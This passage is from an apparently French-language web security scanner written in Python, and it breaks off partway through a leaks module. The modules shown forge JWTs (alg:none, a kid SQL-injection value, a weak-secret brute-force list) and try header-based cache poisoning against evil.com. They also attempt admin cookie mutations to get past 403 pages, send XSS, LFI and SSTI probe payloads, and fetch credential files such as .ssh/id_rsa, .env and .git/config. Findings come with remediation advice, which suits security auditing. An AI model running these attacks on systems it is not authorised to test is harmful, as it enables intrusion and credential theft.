                _console_print(f"       {X.DIM}↳ {snip}{X.W}")
            found += 1

    if not found:
        log_ok("Aucun IDOR confirmé")


# ══════════════════════════════════════════════════════════════════
# MODULE JWT ATTACKS
# ══════════════════════════════════════════════════════════════════

_JWT_RE = re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]*')

_JWT_WEAK_SECRETS = [
    "", "secret", "password", "123456", "qwerty", "jwt_secret",
    "your-256-bit-secret", "your-secret-key", "changeme", "admin",
    "test", "key", "private", "HS256", "JWT", "token", "access",
    "auth", "supersecret", "myapp", "laravel", "django-insecure",
    "spring", "express", "flask", "rails", "appkey", "appSecret",
    "dev", "development", "prod", "production", "staging",
    "s3cr3t", "p@ssw0rd", "welcome1", "letmein", "football",
    "abc123", "monkey", "master", "hello", "shadow", "sunshine",
    "princess", "dragon", "pass", "1234567890", "trustno1",
]


def _b64url_decode(s: str) -> bytes:
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def _jwt_parts(token: str) -> Optional[tuple]:
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header  = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts
    except Exception:
        return None

def _jwt_forge_none(token: str) -> Optional[str]:
    """alg:none — supprime la signature."""
    p = _jwt_parts(token)
    if not p:
        return None
    header, payload, parts = p
    for alg_none in ("none", "None", "NONE", "nOnE"):
        header["alg"] = alg_none
        enc = _b64url_encode(json.dumps(header, separators=(",",":")).encode())
        yield f"{enc}.{parts[1]}."

def _jwt_forge_hs256(token: str, secret: str) -> Optional[str]:
    """Re-signe avec un secret faible."""
    p = _jwt_parts(token)
    if not p:
        return None
    header, payload, parts = p
    header["alg"] = "HS256"
    new_hdr = _b64url_encode(json.dumps(header, separators=(",",":")).encode())
    msg = f"{new_hdr}.{parts[1]}".encode()
    sig = _hmac.new(secret.encode(), msg, hashlib.sha256).digest()
    return f"{new_hdr}.{parts[1]}.{_b64url_encode(sig)}"

def _jwt_forge_kid_sqli(token: str) -> Optional[str]:
    """kid SQL injection — injecte dans le champ kid."""
    p = _jwt_parts(token)
    if not p:
        return None
    header, payload, parts = p
    if "kid" not in header:
        return None
    header["kid"] = "' UNION SELECT 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' --"
    new_hdr = _b64url_encode(json.dumps(header, separators=(",",":")).encode())
    # Signe avec 'a'*32 comme secret correspondant à la valeur injectée
    msg = f"{new_hdr}.{parts[1]}".encode()
    sig = _hmac.new(b"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", msg, hashlib.sha256).digest()
    return f"{new_hdr}.{parts[1]}.{_b64url_encode(sig)}"


def _jwt_try_token(token: str, url: str, http, cookie_name: str = None) -> Optional[tuple]:
    """Tente d'utiliser un token forgé sur l'URL d'origine."""
    def _req(t):
        extra = {}
        if cookie_name:
            extra = {"Cookie": f"{cookie_name}={t}"}
        else:
            extra = {"Authorization": f"Bearer {t}"}
        return _bypass_raw_get(url, extra, http, timeout=8)

    # Baseline avec token original
    r_orig = _req(token)
    if not r_orig or r_orig["status"] in (401, 403):
        return None
    hash_orig = _body_hash(r_orig.get("body",""))

    # alg:none
    for forged in _jwt_forge_none(token):
        r = _req(forged)
        if r and r["status"] not in (401, 403) and _body_hash(r.get("body","")) != hash_orig:
            return ("alg:none", forged, r)
        # Also test if 200 (meaning auth bypass even if content same)
        if r and r["status"] == 200:
            return ("alg:none", forged, r)

    # kid SQLi
    kid_forged = _jwt_forge_kid_sqli(token)
    if kid_forged:
        r = _req(kid_forged)
        if r and r["status"] == 200:
            return ("kid SQLi", kid_forged, r)

    # Weak secret brute-force
    for secret in _JWT_WEAK_SECRETS:
        forged = _jwt_forge_hs256(token, secret)
        if not forged:
            continue
        r = _req(forged)
        if r and r["status"] == 200:
            return (f"weak secret: '{secret}'", forged, r)

    return None


def mod_jwt(state, http, tor):
    log_section("MODULE JWT — Attaques sur les JSON Web Tokens")

    # ── 1. Découverte des JWTs ────────────────────────────────────
    jwt_tokens: Dict[str, dict] = {}  # token → {url, cookie_name}

    urls_to_scan = [state.base_url] + list(state.crawled_urls)[:30]
    for url in urls_to_scan:
        r = http.get(url, timeout=8, retries=0)
        if not r:
            continue
        body  = r.get("body","")
        hdrs  = r.get("headers", {})

        # Dans le corps (localStorage injections, debug output, etc.)
        for m in _JWT_RE.finditer(body):
            jwt_tokens[m.group(0)] = {"url": url, "cookie_name": None}

        # Dans Set-Cookie
        cookies_raw = hdrs.get("set-cookie","") or hdrs.get("Set-Cookie","")
        for m in _JWT_RE.finditer(cookies_raw):
            # Retrouver le nom du cookie
            for part in cookies_raw.split(";"):
                kv = part.strip().split("=", 1)
                if len(kv) == 2 and _JWT_RE.match(kv[1].strip()):
                    jwt_tokens[m.group(0)] = {"url": url, "cookie_name": kv[0].strip()}
                    break

        # Dans Authorization header (réponse proxiée ou CORS preflight)
        auth = hdrs.get("authorization","") or hdrs.get("Authorization","")
        for m in _JWT_RE.finditer(auth):
            jwt_tokens[m.group(0)] = {"url": url, "cookie_name": None}

    # Aussi les cookies d'auth déjà connus
    for name, val in http._auth_cookies.items():
        for m in _JWT_RE.finditer(val):
            jwt_tokens[m.group(0)] = {"url": state.base_url, "cookie_name": name}

    if not jwt_tokens:
        log_ok("Aucun JWT découvert")
        return

    log_info(f"{len(jwt_tokens)} JWT(s) découvert(s)")
    for tok, meta in list(jwt_tokens.items())[:3]:
        p = _jwt_parts(tok)
        if p:
            header, payload, _ = p
            log_info(f"  alg={header.get('alg','?')} | sub={payload.get('sub',payload.get('user','?'))} | exp={payload.get('exp','?')}")

    # ── 2. Attaques ───────────────────────────────────────────────
    log_sub("Forge & replay")
    found = 0
    for token, meta in list(jwt_tokens.items())[:10]:
        url         = meta["url"]
        cookie_name = meta["cookie_name"]
        result      = _jwt_try_token(token, url, http, cookie_name)
        if not result:
            continue
        attack, forged, r = result
        found += 1
        is_alg_none = "alg:none" in attack
        is_weak     = "weak secret" in attack
        sev  = "CRITIQUE" if (is_alg_none or is_weak) else "HAUT"
        cvss = CVSS_PRESETS["HAUT_JWT_NONE"] if is_alg_none else CVSS_PRESETS["HAUT_JWT_WEAK"]
        snip = _body_snippet(r.get("body",""))
        state.add(Finding(
            severity=sev, category="jwt",
            title=f"JWT — {attack}",
            detail=f"Token forgé accepté par le serveur | HTTP {r['status']}",
            url=url,
            evidence=f"Forged: {forged[:120]}\n↳ {snip}",
            remediation=(
                "Ne jamais accepter alg:none. "
                "Utiliser une bibliothèque JWT qui valide strictement l'algorithme attendu. "
                "Utiliser un secret HS256 d'au moins 256 bits aléatoires. "
                "Préférer RS256/ES256 (asymétrique) pour éviter le vol de secret."
            ),
            cvss=cvss,
        ))
        log_vuln(sev, f"JWT {attack} — {url[-60:]}", evidence=forged[:80])
        if snip:
            _console_print(f"       {X.DIM}↳ {snip}{X.W}")

    if not found:
        log_ok("Aucune vulnérabilité JWT confirmée")


# ══════════════════════════════════════════════════════════════════
# MODULE CACHE POISONING
# ══════════════════════════════════════════════════════════════════

_CACHE_PROBE_HEADERS = [
    ("X-Forwarded-Host",    "evil.com"),
    ("X-Host",              "evil.com"),
    ("X-Forwarded-Server",  "evil.com"),
    ("X-Forwarded-Scheme",  "evil"),
    ("X-Original-URL",      "/evil"),
    ("X-Rewrite-URL",       "/evil"),
    ("X-Forwarded-For",     "evil.com"),
    ("Forwarded",           "host=evil.com"),
    ("X-Http-Host-Override","evil.com"),
    ("X-Forwarded-Port",    "8888"),
    ("X-ProxyUser-Ip",      "evil.com"),
]

_CACHE_MARKER = "WVHCP9921"


def mod_cache_poison(state, http, tor):
    log_section("MODULE CACHE POISONING — Unkeyed Header Detection")

    urls_to_test = [state.base_url]
    # Ajouter quelques pages statiques (susceptibles d'être mises en cache)
    for url in list(state.crawled_urls)[:20]:
        parsed = urllib.parse.urlparse(url)
        ext = os.path.splitext(parsed.path)[1].lower()
        if ext in ("", ".html", ".htm", ".php", ".asp", ".aspx"):
            urls_to_test.append(url)

    log_info(f"Test cache poisoning sur {min(len(urls_to_test),20)} URLs")
    found = 0

    def _test_url(url):
        # Baseline sans header spécial
        r_clean = _bypass_raw_get(url, {}, http)
        if not r_clean or r_clean["status"] not in (200, 301, 302):
            return None
        body_clean = r_clean.get("body","")

        results = []
        for hdr_name, hdr_val in _CACHE_PROBE_HEADERS:
            # Injecter un marqueur unique pour voir s'il est reflété
            marker_val = f"{hdr_val}-{_CACHE_MARKER}"
            r = _bypass_raw_get(url, {hdr_name: marker_val}, http)
            if not r:
                continue
            body = r.get("body","")

            # Réflexion directe dans le corps
            if _CACHE_MARKER in body or marker_val in body or hdr_val in body:
                results.append((hdr_name, marker_val, "reflected in body", r))
                continue

            # Réflexion dans les headers de réponse (Location, Link, etc.)
            for hk, hv in r.get("headers",{}).items():
                if _CACHE_MARKER in str(hv) or hdr_val in str(hv):
                    results.append((hdr_name, marker_val, f"reflected in header {hk}", r))
                    break

            # Changement de taille significatif sans réflexion visible
            # → le header influence la réponse mais est peut-être encodé/transformé
            if abs(r["size"] - r_clean["size"]) > 200:
                results.append((hdr_name, marker_val, "response size changed", r))

        return results if results else None

    with ThreadPoolExecutor(max_workers=10) as pool:
        futs = {pool.submit(_test_url, u): u for u in urls_to_test[:20]}
        for fut in as_completed(futs):
            url     = futs[fut]
            results = fut.result()
            if not results:
                continue
            for hdr_name, hdr_val, reason, r in results:
                found += 1
                snip = _body_snippet(r.get("body",""))
                state.add(Finding(
                    severity="HAUT", category="cache",
                    title=f"Cache Poisoning — {hdr_name}",
                    detail=f"Header non-keyed influençant la réponse: {reason}",
                    url=url,
                    evidence=f"{hdr_name}: {hdr_val}\n{reason}\n↳ {snip}",
                    remediation=(
                        "Ne pas inclure de headers non-fiables dans les réponses cachées. "
                        "Configurer le cache pour ignorer les headers non-keyed. "
                        "Utiliser Vary: header pour les headers qui influencent la réponse. "
                        "Varnish/Cloudflare: configurer unset bereq.http.X-Forwarded-Host dans VCL."
                    ),
                    cvss=CVSS_PRESETS["HAUT_CACHE"],
                ))
                log_vuln("HAUT", f"Cache Poisoning: {hdr_name} → {url[-60:]}", evidence=reason)
                if snip:
                    _console_print(f"       {X.DIM}↳ {snip}{X.W}")

    if not found:
        log_ok("Aucun header non-keyed détecté")


# ══════════════════════════════════════════════════════════════════
# MODULE BYPASS403 — Cookie/Token Manipulation (catégorie E)
# ══════════════════════════════════════════════════════════════════

_COOKIE_PRIVILEGE_MUTATIONS = [
    # Escalade de rôle via cookie
    ("role",       ["admin", "administrator", "superuser", "root", "staff", "manager"]),
    ("isAdmin",    ["true", "1", "yes"]),
    ("is_admin",   ["true", "1", "yes"]),
    ("admin",      ["true", "1", "yes"]),
    ("privilege",  ["admin", "superuser", "9", "999"]),
    ("level",      ["admin", "10", "99", "999"]),
    ("group",      ["admin", "administrators", "superusers"]),
    ("user_type",  ["admin", "superadmin", "staff"]),
    ("access",     ["admin", "all", "full", "unrestricted"]),
    ("debug",      ["true", "1", "yes"]),
    ("internal",   ["true", "1"]),
    ("trusted",    ["true", "1"]),
    ("verified",   ["true", "1"]),
    ("superuser",  ["true", "1"]),
    ("staff",      ["true", "1"]),
]


def _build_cookie_header(original_cookies: dict, extra: dict) -> str:
    merged = dict(original_cookies)
    merged.update(extra)
    return "; ".join(f"{k}={v}" for k, v in merged.items())


def mod_bypass403_cookies(state, http, targets=None):
    """Extension du bypass 403 : manipulation de cookies/tokens de privilège (parallélisée)."""
    log_sub("Bypass 403 — Cookies")

    # ── Découverte des cibles en parallèle ────────────────────────
    if targets is None:
        targets = set()
        quick = ["/admin", "/admin/", "/dashboard", "/panel",
                 "/api/admin", "/management", "/console"]
        with ThreadPoolExecutor(max_workers=10) as pool:
            futs = {pool.submit(http.get, f"{state.base_url}{p}", 6, 0): p for p in quick}
            for fut in as_completed(futs):
                r = fut.result()
                if r and r["status"] in (401, 403):
                    targets.add(f"{state.base_url}{futs[fut]}")
        for f in state.findings:
            if f.url and f.url.startswith("http"):
                targets.add(f.url)

    if not targets:
        return

    orig_cookies = dict(http._auth_cookies)
    target_list  = list(targets)[:10]   # max 10 URLs (était 20)

    # Aplatir toutes les combinaisons (url, cookie_name, val)
    tasks = [
        (target_url, cookie_name, val)
        for target_url in target_list
        for cookie_name, values in _COOKIE_PRIVILEGE_MUTATIONS
        for val in values
    ]
    log_verbose(f"  {len(tasks)} combinaisons cookie × {len(target_list)} URL(s)")

    # Baselines par URL (une seule requête par URL, mutualisée)
    baselines: dict = {}
    for target_url in target_list:
        parsed  = urllib.parse.urlparse(target_url)
        base    = f"{parsed.scheme}://{parsed.netloc}"
        r_403   = _bypass_raw_get(target_url, {}, http)
        _, sz404 = _baseline_404_simple(base, http)
        baselines[target_url] = (_body_hash(r_403.get("body","") if r_403 else ""), sz404)

    found = 0
    lock  = threading.Lock()

    def _test_cookie(task):
        nonlocal found
        target_url, cookie_name, val = task
        hash_403, size404 = baselines[target_url]
        cookie_hdr = _build_cookie_header(orig_cookies, {cookie_name: val})
        r = _bypass_raw_get(target_url, {"Cookie": cookie_hdr}, http)
        if not r:
            return
        if (r["status"] in (200, 201)
                and _body_hash(r.get("body","")) != hash_403
                and abs(r["size"] - size404) > 100):
            snip = _body_snippet(r.get("body",""))
            desc = f"Cookie: {cookie_name}={val}"
            with lock:
                found += 1
                state.add(Finding(
                    severity="CRITIQUE", category="bypass403",
                    title=f"Bypass 403 — {desc}",
                    detail=f"Accès admin via cookie | HTTP {r['status']}",
                    url=target_url,
                    evidence=f"{desc}\n↳ {snip}",
                    remediation=(
                        "Ne jamais faire confiance aux cookies côté client pour les décisions "
                        "d'autorisation. Stocker rôles/privilèges côté serveur (session server-side). "
                        "Signer les cookies avec HMAC si stockage client nécessaire."
                    ),
                    cvss=9.1,
                ))
                log_vuln("CRITIQUE", f"Cookie bypass: {desc} → {target_url[-60:]}")
                if snip:
                    _console_print(f"       {X.DIM}↳ {snip}{X.W}")

    with ThreadPoolExecutor(max_workers=20) as pool:
        list(pool.map(_test_cookie, tasks))

    if not found:
        log_info("  Aucun bypass par cookie détecté")


def _baseline_404_simple(base: str, http) -> tuple:
    """Retourne (hash_404, size_404) pour un host donné."""
    fake = http.get(f"{base}/__wvh_nonexistent_{int(time.time())}__", timeout=6, retries=0)
    body = fake.get("body","") if fake else ""
    return _body_hash(body), (fake["size"] if fake else 0)


# ══════════════════════════════════════════════════════════════════
# MODULE LEAKS — Secrets, Source Maps, Entropy, HTML Comments, Errors
# ══════════════════════════════════════════════════════════════════

import math as _math

# ── Patterns de secrets étendus ───────────────────────────────────
_LEAK_SECRET_PATTERNS = [
    # Cloud providers
    (r"AKIA[0-9A-Z]{16}",                          "AWS Access Key ID",       "CRITIQUE"),
    (r"(?:aws[_\-.]?secret|AWS_SECRET)[^'\"=\s]*['\"\s:=]+([A-Za-z0-9/+=]{40})",
                                                    "AWS Secret Key",          "CRITIQUE"),
    (r"AIza[0-9A-Za-z_\-]{35}",                    "Google API Key",          "CRITIQUE"),
    (r"ya29\.[0-9A-Za-z_\-]{30,}",                 "Google OAuth Token",      "CRITIQUE"),
    (r"[Aa]zure[^'\"]{0,30}['\"][0-9a-zA-Z/+]{43}=['\"]",
                                                    "Azure Storage Key",       "CRITIQUE"),
    (r"AccountKey=[a-zA-Z0-9+/]{86}==",            "Azure Storage ConnectionString","CRITIQUE"),
    (r"AZURE_CLIENT_SECRET['\"\s:=]+([a-zA-Z0-9~._\-]{34,})",
                                                    "Azure Client Secret",     "CRITIQUE"),
    # Paiement / SaaS
    (r"sk[-_]live[-_][a-zA-Z0-9]{24,}",            "Stripe Secret Live",      "CRITIQUE"),
    (r"rk[-_]live[-_][a-zA-Z0-9]{24,}",            "Stripe Restricted Live",  "CRITIQUE"),
    (r"pk[-_]live[-_][a-zA-Z0-9]{24,}",            "Stripe Public Live",      "HAUT"),
    (r"AC[a-z0-9]{32}",                             "Twilio Account SID",      "HAUT"),
    (r"SK[a-z0-9]{32}",                             "Twilio API Key",          "CRITIQUE"),
    (r"SG\.[a-zA-Z0-9_\-]{22}\.[a-zA-Z0-9_\-]{43}","SendGrid API Key",        "CRITIQUE"),
    (r"key-[a-zA-Z0-9]{32}",                        "Mailgun API Key",         "CRITIQUE"),
    (r"whsec_[a-zA-Z0-9]{32,}",                     "Stripe Webhook Secret",   "CRITIQUE"),
    (r"sq0atp-[0-9A-Za-z_\-]{22}",                  "Square Access Token",     "CRITIQUE"),
    (r"sq0csp-[0-9A-Za-z_\-]{43}",                  "Square OAuth Secret",     "CRITIQUE"),
    # Code hosting
    (r"ghp_[a-zA-Z0-9]{36}",                        "GitHub PAT",              "CRITIQUE"),
    (r"gho_[a-zA-Z0-9]{36}",                        "GitHub OAuth",            "CRITIQUE"),
    (r"ghs_[a-zA-Z0-9]{36}",                        "GitHub Server-to-Server", "CRITIQUE"),
    (r"glpat-[a-zA-Z0-9\-]{20,}",                   "GitLab Token",            "CRITIQUE"),
    (r"ATBB[a-zA-Z0-9]{28}",                         "Bitbucket Token",         "CRITIQUE"),
    # Communication / collaboration
    (r"xox[baprs]-[a-zA-Z0-9\-]{10,}",              "Slack Token",             "CRITIQUE"),
    (r"hooks\.slack\.com/services/[A-Z0-9/]+",       "Slack Webhook",           "HAUT"),
    (r"discord(?:app)?.com/api/webhooks/[0-9]+/[a-zA-Z0-9_\-]+",
                                                     "Discord Webhook",         "HAUT"),
    (r"[Ff]irebase[^'\"]{0,30}['\"]AAAA[A-Za-z0-9_\-]{7}:[A-Za-z0-9_\-]{140}['\"]",
                                                     "Firebase Server Key",     "CRITIQUE"),
    (r"AP[a-zA-Z0-9]{140}",                          "Firebase/FCM Push Key",   "HAUT"),
    # Infrastructure / DB
    (r"-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----",
                                                     "Private Key",             "CRITIQUE"),
    (r"(?:mongodb(?:\+srv)?://)[^\s'\"<>]+",         "MongoDB URI",             "CRITIQUE"),
    (r"(?:postgres(?:ql)?://)[^\s'\"<>]+",           "PostgreSQL URI",          "CRITIQUE"),
    (r"(?:mysql://)[^\s'\"<>]+",                     "MySQL URI",               "CRITIQUE"),
    (r"(?:redis://)[^\s'\"<>]+",                     "Redis URI",               "HAUT"),
    (r"(?:amqp://)[^\s'\"<>]+",                      "RabbitMQ URI",            "HAUT"),
    (r"jdbc:[a-z]+://[^\s'\"<>]+",                   "JDBC Connection String",  "CRITIQUE"),
    # AI / ML
    (r"sk-[a-zA-Z0-9]{20,}T3BlbkFJ[a-zA-Z0-9]{20,}","OpenAI API Key",         "CRITIQUE"),
    (r"sk-ant-api[0-9a-zA-Z\-]{30,}",                "Anthropic API Key",       "CRITIQUE"),
    # NPM / package managers
    (r"npm_[a-zA-Z0-9]{36}",                         "NPM Token",               "CRITIQUE"),
    # Tokens génériques à haute entropie
    (r"(?:api[_\-.]?key|apikey|api[_\-.]?token|access[_\-.]?token|auth[_\-.]?token|secret[_\-.]?key)"
     r"\s*[:=]\s*['\"]([a-zA-Z0-9_\-./+]{20,80})['\"]",
                                                     "API Key/Token",           "HAUT"),
    (r"(?:password|passwd|pwd)\s*[:=]\s*['\"]([^'\"]{8,80})['\"]",
                                                     "Password hardcodé",       "HAUT"),
    (r"Bearer\s+([a-zA-Z0-9\-._~+/]{30,})",         "Bearer Token",            "HAUT"),
    # PII
    (r"\b[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}\b",
                                                     "Email Address",           "INFO"),
    (r"\b(?:\+?1[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}\b",
                                                     "Phone Number",            "INFO"),
    # Internal network
    (r"\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})\b",
                                                     "Internal IP Address",     "MOYEN"),
    # Paths internes
    (r"(?:/home/[a-zA-Z0-9_\-]+|/var/www|/etc/[a-zA-Z]+|/usr/(?:local/)?(?:lib|share|bin)|C:\\[Uu]sers\\[^<>\s\"]{3,})",
                                                     "Internal Path Disclosure","MOYEN"),
]

# Faux positifs à ignorer
_LEAK_FP = [
    "example","test","placeholder","xxx","your_","CHANGE","{{","process.env",
    "ENV[","getenv","os.environ","config.","import.meta","<your","<api",
    "REPLACE","INSERT","undefined","null","123456","password123","test123",
    "foobar","sample","demo","dummy","fake",
]

# ── Shannon entropy ───────────────────────────────────────────────

def _shannon_entropy(s: str) -> float:
    if not s:
        return 0.0
    freq = Counter(s)
    n = len(s)
    return -sum((c / n) * _math.log2(c / n) for c in freq.values())

# Charset signatures pour la détection entropy
_B64_CHARS  = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=")
_HEX_CHARS  = set("0123456789abcdefABCDEF")

def _looks_like_secret(s: str) -> bool:
    """Heuristique : entropie élevée + charset base64/hex + longueur typique d'un secret."""
    if len(s) < 20 or len(s) > 120:
        return False
    ent = _shannon_entropy(s)
    if set(s).issubset(_HEX_CHARS) and ent > 3.5 and len(s) >= 32:
        return True
    if set(s).issubset(_B64_CHARS) and ent > 4.5 and len(s) >= 24:
        return True
    if ent > 5.0 and len(s) >= 20:
        return True
    return False

# ── Source maps ──────────────────────────────────────────────────

def _parse_source_map(content: str) -> Optional[dict]:
    """Parse un fichier .js.map et retourne les sources + sourcesContent."""
    try:
        data = json.loads(content)
        if data.get("version") != 3:
            return None
        return {
            "sources":        data.get("sources", []),
            "sources_content": data.get("sourcesContent", []),
            "file":           data.get("file", ""),
        }
    except Exception:
        return None

# ── Error triggering ─────────────────────────────────────────────

_ERROR_TRIGGERS = [
    ("'",                   "SQL quote"),
    ("\"",                  "double quote"),
    ("{{7*7}}",             "SSTI probe"),
    ("<?php echo 1; ?>",    "PHP tag"),
    ("<script>alert(1)</script>", "XSS tag"),
    ("${7*7}",              "EL injection"),
    ("../../../../etc/passwd","LFI probe"),
    ("%00",                 "null byte"),
    ("A" * 8192,            "buffer overflow"),
    ("1/0",                 "division by zero"),
    ("[object Object]",     "JS prototype leak"),
]

_ERROR_PATTERNS = [
    ("Traceback (most recent call last)", "Python traceback",   "HAUT"),
    ("at Object.<anonymous>",             "Node.js stacktrace", "HAUT"),
    ("java.lang.",                         "Java exception",     "HAUT"),
    ("javax.servlet.",                     "Java servlet error", "HAUT"),
    ("System.Exception",                   ".NET exception",     "HAUT"),
    ("Microsoft.AspNetCore",               "ASP.NET Core error", "HAUT"),
    ("ORA-\\d{5}",                         "Oracle SQL error",   "HAUT"),
    ("You have an error in your SQL syntax","MySQL error",       "HAUT"),
    ("SQLSTATE",                            "SQL error",         "HAUT"),
    ("PDOException",                        "PHP PDO error",     "HAUT"),
    ("Call to a member function",           "PHP fatal error",   "HAUT"),
    ("Fatal error:",                        "PHP fatal error",   "HAUT"),
    ("Warning: ",                           "PHP warning",       "MOYEN"),
    ("Django Version:",                     "Django debug page", "CRITIQUE"),
    ("DEBUG = True",                        "Django debug mode", "CRITIQUE"),
    ("Laravel",                             "Laravel error page","HAUT"),
    ("Whoops! There was an error",          "Whoops error page", "HAUT"),
    ("rack.errors",                         "Ruby/Rack error",   "HAUT"),
    ("ActionDispatch::DebugExceptions",     "Rails exception",   "HAUT"),
    ("Internal Server Error",               "500 generic",       "MOYEN"),
    ("mongod",                              "MongoDB error",     "HAUT"),
]

# ── Wordlist fichiers sensibles supplémentaires ───────────────────

_LEAK_EXTRA_PATHS = [
    # Source maps
    ("/js/app.js.map", "/static/js/main.chunk.js.map", "/assets/app.js.map",
     "/dist/bundle.js.map", "/public/js/app.js.map"),
    # Logs
    ("/app.log", "/error.log", "/debug.log", "/access.log", "/application.log",
     "/laravel.log", "/storage/logs/laravel.log", "/logs/app.log",
     "/var/log/app.log", "/log/development.log", "/log/production.log"),
    # Backups config
    ("/config.php.bak", "/config.php~", "/config.php.old", "/config.php.orig",
     "/wp-config.php.bak", "/settings.py.bak", "/application.properties.bak",
     "/.env.backup", "/.env.production", "/.env.local", "/.env.development",
     "/database.yml", "/database.yml.bak", "/secrets.yml"),
    # Debug / info
    ("/info.php", "/test.php", "/phptest.php", "/debug.php",
     "/trace", "/_debug", "/__debug__", "/dev/null", "/_profiler",
     "/telescope", "/horizon", "/debugbar"),
    # Dumps / exports
    ("/dump.sql", "/backup.sql", "/db.sql", "/database.sql",
     "/data.sql", "/export.sql", "/schema.sql",
     "/backup.zip", "/backup.tar.gz", "/src.zip", "/source.zip",
     "/www.zip", "/html.zip", "/htdocs.tar.gz"),
    # Git / VCS
    ("/.git/COMMIT_EDITMSG", "/.git/config", "/.git/packed-refs",
     "/.git/refs/heads/main", "/.git/refs/heads/master",
     "/.svn/entries", "/.svn/wc.db", "/.hg/hgrc"),
    # Tokens / keys
    ("/id_rsa", "/id_ed25519", "/.ssh/id_rsa", "/server.key",
     "/private.key", "/ssl.key", "/tls.key"),
    # CI/CD
    ("/.travis.yml", "/.circleci/config.yml", "/.github/workflows",
     "/Jenkinsfile", "/Dockerfile", "/docker-compose.yml",
     "/docker-compose.prod.yml", "/.dockerenv"),
    # Package managers avec tokens potentiels
    ("/.npmrc", "/.pypirc", "/.netrc", "/.gem/credentials",
     "/composer.json", "/package.json"),
]

_LEAK_EXTRA_PATHS_FLAT = [p for group in _LEAK_EXTRA_PATHS for p in group]


def mod_leaks(state, http, tor):
    log_section("MODULE LEAKS — Secrets, Source Maps, Entropy, Erreurs, Disclosure")

    # ── 1. Source Maps ────────────────────────────────────────────
    log_sub("Source Maps")
    map_found = 0

    js_files_to_check = list(state.js_files)[:30]
    # Aussi vérifier les JS connus depuis les crawled URLs
    for url in list(state.crawled_urls)[:100]:
        if url.endswith(".js"):
            js_files_to_check.append(url)

    def _check_sourcemap(js_url: str):
        map_url = js_url + ".map"
        r = http.get(map_url, timeout=8, retries=0)
        if not r or r["status"] != 200:
            return None
        sm = _parse_source_map(r["body"])
        if not sm:
            return None
        return (map_url, sm)

    with ThreadPoolExecutor(max_workers=15) as pool:
        futs = {pool.submit(_check_sourcemap, u): u for u in js_files_to_check}
        for fut in as_completed(futs):
            res = fut.result()
            if not res:
                continue
            map_url, sm = res
            map_found += 1
            sources = sm["sources"]
            has_content = bool(sm["sources_content"])
            detail = (f"{len(sources)} fichiers source exposés"
                      + (" + contenu complet inclus" if has_content else ""))
            log_vuln("CRITIQUE" if has_content else "HAUT",
                     f"Source Map: {map_url[-70:]}", detail)
            state.add(Finding(
                severity="CRITIQUE" if has_content else "HAUT",
                category="leak",
                title=f"Source Map exposée — {map_url.split('/')[-1]}",
                detail=detail,
                url=map_url,
                evidence="\n".join(sources[:10]),
                remediation=(
                    "Supprimer les fichiers .js.map du serveur de production. "
                    "Webpack: mettre devtool: false en production. "
                    "Vite/Rollup: désactiver sourcemap dans vite.config.js."
                ),
                cvss=8.6,
            ))
            # Scanner le sourcesContent pour des secrets
            if has_content:
                for i, src_code in enumerate(sm["sources_content"]):
                    if not src_code:
                        continue
                    src_name = sources[i] if i < len(sources) else f"source_{i}"
                    _scan_content_for_secrets(src_code, src_name, state,
                                              origin=f"sourcemap:{map_url}")

    if not map_found:
        log_ok("Aucune source map accessible")

    # ── 2. Fichiers sensibles supplémentaires ─────────────────────
    log_sub("Fichiers sensibles étendus")
    extra_found = 0

    def _check_extra(path: str):
        r = http.get(f"{state.base_url}{path}", timeout=7, retries=0)
        if not r or r["status"] not in (200, 206):
            return None
        # Vérifier que c'est du vrai contenu (pas une 404 déguisée)
        body = r.get("body","")
        if len(body) < 10:
            return None
        # Page d'erreur générique déguisée en 200
        bl = body.lower()
        if any(kw in bl for kw in ("not found", "404", "no such file", "forbidden")):
            return None
        return (path, r)

    with ThreadPoolExecutor(max_workers=20) as pool:
        futs = {pool.submit(_check_extra, p): p for p in _LEAK_EXTRA_PATHS_FLAT}
        for fut in as_completed(futs):
            res = fut.result()
            if not res:
                continue
            path, r = res
            extra_found += 1
            body  = r.get("body","")
            snip  = _body_snippet(body)
            is_log     = any(x in path for x in (".log", "/log"))
            is_backup  = any(x in path for x in (".bak","~",".old",".orig",".backup"))
            is_git     = "/.git/" in path or "/.svn/" in path
            is_key     = any(x in path for x in ("id_rsa","id_ed25519",".key","private"))
            is_db_dump = any(x in path for x in (".sql",".dump"))
            is_env     = ".env" in path
            is_map     = path.endswith(".map")
            if is_key:
                sev, cvss = "CRITIQUE", 9.8
            elif is_env or is_db_dump or is_git:
                sev, cvss = "CRITIQUE", 9.1
            elif is_backup or is_log:
                sev, cvss = "HAUT", 7.5
            else:
                sev, cvss = "MOYEN", 5.3
            state.add(Finding(
                severity=sev, category="leak",
                title=f"Fichier sensible exposé: {path}",
                detail=f"HTTP 200 | {r['size']}B",
                url=f"{state.base_url}{path}",
                evidence=snip,
                remediation=(
                    "Supprimer ou restreindre l'accès au fichier. "
                    "Configurer le serveur web pour bloquer l'accès aux fichiers de backup/config."
                ),
                cvss=cvss,
            ))
            log_vuln(sev, f"Fichier: {path}", evidence=snip[:60])
            # Scanner le contenu pour des secrets
            _scan_content_for_secrets(body, path, state, origin=f"file:{path}")

    if not extra_found:
        log_ok("Aucun fichier sensible supplémentaire trouvé")

    # ── 3. Scan HTML comments & meta disclosure ───────────────────
    log_sub("HTML Comments & Info Disclosure")
    comment_found = 0
    _HTML_COMMENT_RE = re.compile(r'<!--(.*?)-->', re.DOTALL)
    _INTERESTING_COMMENT = re.compile(
